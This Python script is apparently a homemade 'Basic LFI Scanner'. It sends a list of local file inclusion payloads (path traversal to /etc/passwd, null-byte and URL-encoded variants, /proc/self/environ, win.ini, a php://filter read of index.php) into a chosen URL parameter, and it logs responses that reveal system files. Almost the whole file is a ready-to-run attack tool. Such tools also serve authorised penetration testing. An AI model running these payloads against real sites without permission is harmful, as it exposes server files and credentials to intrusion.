import requests
import sys

print("=========================================")
print("Welcome to Basic LFI Scanner\n")

args = sys.argv

if "-u" not in args or "-p" not in args:
    print("Usage: python lfi_scanner.py -u <url> -p <parameter>")
    sys.exit(1)

try:
    url = args[args.index("-u") + 1]
    param = args[args.index("-p") + 1]
except IndexError:
    print("Usage: python lfi_scanner.py -u <url> -p <parameter>")
    sys.exit(1)

normal_params = {param: "test"}
baseline = requests.get(url, params=normal_params)

print("Baseline length:", len(baseline.text))

lfi_payloads = [
    "../../../../etc/passwd",
    "../../../etc/passwd",
    "../../etc/passwd",
    "/etc/passwd",
    "../../../../etc/passwd%00",
    "..%2f..%2f..%2f..%2fetc%2fpasswd",
    "../../../../proc/self/environ",
    "../../../../windows/win.ini",
    "..\\..\\..\\..\\windows\\win.ini",
    "php://filter/read=convert.base64-encode/resource=index.php",
    "file:///etc/passwd"
]

for payload in lfi_payloads:
    test_params = {param: payload}
    r = requests.get(url, params=test_params)

    print("\nTesting payload:", payload)

    if "root:x:0:0" in r.text:
        print("[!!!] LFI FOUND (Linux)")
        with open("lfi_report.txt", "a") as f:
            f.write(f"LFI Found | {url} | {param}={payload}\n")

    if "[extensions]" in r.text.lower():
        print("[!!!] LFI FOUND (Windows)")
        with open("lfi_report.txt", "a") as f:
            f.write(f"LFI Found | {url} | {param}={payload}\n")

print("\n=========================================")
print("Scan completed")
print("Developed by sudo_0xksh")
